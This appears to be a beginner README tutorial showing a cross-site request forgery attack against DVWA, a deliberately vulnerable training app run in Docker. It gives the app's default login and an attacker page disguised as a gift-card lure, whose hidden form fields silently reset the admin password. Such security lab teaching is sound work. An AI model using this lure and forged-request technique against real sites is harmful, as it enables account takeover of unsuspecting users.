# 🔐 DVWA -- Cross Site Request Forgery (CSRF) Practical Demo

A simple and beginner-friendly demonstration of how **CSRF attacks**
work using **Damn Vulnerable Web Application (DVWA)** running in Docker.

## ⚖️ Legal Disclaimer

This demo is strictly for **educational and ethical purposes**.\
Only use these techniques on systems you **own** or have **explicit
permission** to test.\
⚠️ Unauthorized security testing is illegal.

# 🚀 Setup & Practical Demonstration Guide

## 1️⃣ Start DVWA Using Docker

``` bash
docker run --rm -it -p 8000:80 vulnerables/web-dvwa
```

Open DVWA:\
**http://localhost/dvwa**

### Login Credentials

    Username: admin
    Password: password

### Set Security Level to LOW

DVWA → DVWA Security → Set **Security Level = Low** → Save.

------------------------------------------------------------------------

## 2️⃣ Open the CSRF Vulnerability Page

Go to:\
**DVWA → Vulnerabilities → CSRF**\
or\
**http://localhost/dvwa/vulnerabilities/csrf/**

Inspect the form field names: - `password_new` - `password_conf` -
`Change`

------------------------------------------------------------------------

## 3️⃣ Create Attacker Page (index.html)

``` html
<html>
<body>
<h2>Free Gift Card 😍 Click to Claim</h2>

<form action="http://localhost:8000/vulnerabilities/csrf/" method="GET"> 
    <input type="hidden" name="password_new" value="hackedbyme"> 
    <input type="hidden" name="password_conf" value="hackedbyme"> 
    <input type="hidden" name="Change" value="Change">
    <input type="submit" value="Claim Gift">
</form>

</body>
</html>
```
Open this file in your browser:

``` bash
python -m http.server 8081
```

------------------------------------------------------------------------

## 4️⃣ Perform the Attack

1.  Stay logged in as admin on DVWA\
2.  Open `index.html`\
3.  Click **Claim Gift**\
    DVWA password will silently change.

------------------------------------------------------------------------

## 5️⃣ Proof of Attack

Logout from DVWA → Login again using:

    Username: admin
    Password: hackedbyme

✔️ CSRF attack successful.

------------------------------------------------------------------------

# 👨‍💻 Author

Made with ❤️ by **The Techzeen**
